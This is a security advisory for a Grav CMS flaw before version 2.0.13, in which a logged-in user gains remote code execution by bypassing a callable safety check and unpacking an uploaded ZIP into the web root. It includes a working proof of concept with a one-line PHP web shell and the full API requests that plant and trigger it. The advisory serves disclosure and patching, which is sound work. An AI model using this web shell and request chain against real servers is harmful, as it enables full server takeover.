---
id: "ghsa-r94f-hx44-8jqf"
title: "GHSA-r94f-hx44-8jqf: Grav CMS vulnerable to remote code execution via .zip file upload"
aliases:
  - "GHSA-r94f-hx44-8jqf"
  - "CVE-2026-72819"
order: 79739082
ghsa:
  id: "GHSA-r94f-hx44-8jqf"
  severity: "HIGH"
  published: "2026-09-17T20:45:57Z"
  modified: "2026-09-17T20:45:57Z"
  ecosystems:
    - "Packagist"
  packages:
    - "getgrav/grav"
  cwes:
    - "CWE-94"
---

# GHSA-r94f-hx44-8jqf: Grav CMS vulnerable to remote code execution via .zip file upload

| Field | Value |
| --- | --- |
| Advisory | GHSA-r94f-hx44-8jqf |
| Aliases | CVE-2026-72819 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` |
| CVSS_V4 | `CVSS:4.0/AV:N/AC:L/AT:N/PR:L/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N` |
| Weaknesses | [CWE-94](https://cwe.mitre.org/data/definitions/94.html) |
| Published | 2026-09-17T20:45:57Z |
| Modified | 2026-09-17T20:45:57Z |
| Reviewed by GitHub | 2026-09-17T20:45:57Z |
| Published by NVD | null |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| Packagist | getgrav/grav | introduced 0, fixed 2.0.13 |  |

## Details

##### Summary

A logged-in user can run any command on the server. A settings field can fill itself by calling one of Grav's built-in routines, and a safety check is supposed to allow only harmless ones. The check only recognises a routine when its name is written as one piece of text; named as a pair of values instead, it is not examined at all and is passed as safe. Pointing such a field at the routine that unpacks ZIP archives writes a PHP file from an uploaded archive into the site's public folder, which the server then runs.

##### Details

The check rejects known-dangerous routines and, for those belonging to a component, allows only a short approved list. Both of those cases only apply when the name arrives as a single string. The same routine can be named as a pair (the component and the routine inside it), and in that form the check matches neither case, skips both lists and answers "safe". Grav then calls it, with arguments the attacker supplies in the same field. Any routine shipped with Grav becomes callable.

The one used here is what Grav runs when installing a plugin from an archive. It takes an archive and a destination folder. It does check the names of the files inside, so an archive cannot escape with `../`, but the destination is used exactly as given, so naming the folder the website is served from drops the contents there. Getting the archive in is trivial: ZIP is an accepted upload type and the files inside are never examined, so an archive containing a PHP file uploads as ordinary media to a predictable address.

Everything is set up over the web. Saving a plugin's settings stores the values as sent, and the Flex Objects plugin treats each entry of its own directory list as the address of a file describing fields. Pointing that list at the settings file being saved makes one file act as both, so the malicious field is created through a normal settings save with no file edited on the server.

##### PoC

1. Log in at `http://TARGET/login` (or `/admin`). The session cookie is the only credential needed below.

2. Build and upload the zip file. In the panel this is the Media tab; it is stored unchanged at `/user/media/evil.zip`.

   Zip the shell.php file with the php code mentioned below:
   ```
   shell.php:  <?php system($_GET['c']); ?>
   zip evil.zip shell.php
   ```

3. Send the request (attach your Cookie and X-API-Token):

   ```
   PATCH /api/v1/config/plugins/flex-objects
   Content-Type: application/json

   {
     "directories": ["user/config/plugins/flex-objects.yaml"],
     "title": "Pwn",
     "type": "flex-objects",
     "config": { "data": {
       "object":     "Grav\\Common\\Flex\\Types\\Generic\\GenericObject",
       "collection": "Grav\\Common\\Flex\\Types\\Generic\\GenericCollection",
       "index":      "Grav\\Common\\Flex\\Types\\Generic\\GenericIndex",
       "storage": { "class": "Grav\\Framework\\Flex\\Storage\\SimpleStorage",
                    "options": { "formatter": {"class": "Grav\\Framework\\File\\Formatter\\JsonFormatter"},
                                 "folder": "user-data://flex-objects/pwn.json" } } } },
     "form": { "validation": "loose", "fields": {
       "name": {"type": "text", "label": "Name"},
       "pwn":  {"type": "text", "label": "pwn",
                "data-default@": [["Grav\\Common\\GPM\\Installer", "unZip"],
                                  "user/media/evil.zip",
                                  "/absolute/path/to/grav-docroot"]} } }
   }
   ```

4. Trigger it. In the panel, open the new directory and add an object. As a request (attach your Cookie and X-API-Token):

   ```
   POST /api/v1/flex-objects/flex-objects
   Content-Type: application/json

   {"name": "x"}
   -> 201
   ```

5. Open the file that was written:

   ```
   http://TARGET/shell.php?c=id
   -> PWNED:uid=1000(kali) gid=1000(kali) ...
   ```

##### Impact

Remote code execution by a logged-in user, so the whole server is compromised. Commands run as the web server's account.

## References

- WEB: <https://github.com/getgrav/grav/security/advisories/GHSA-r94f-hx44-8jqf>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-72819>
- PACKAGE: <https://github.com/getgrav/grav>
- WEB: <https://www.vulncheck.com/advisories/grav-cms-before-remote-code-execution-via-zip-upload>
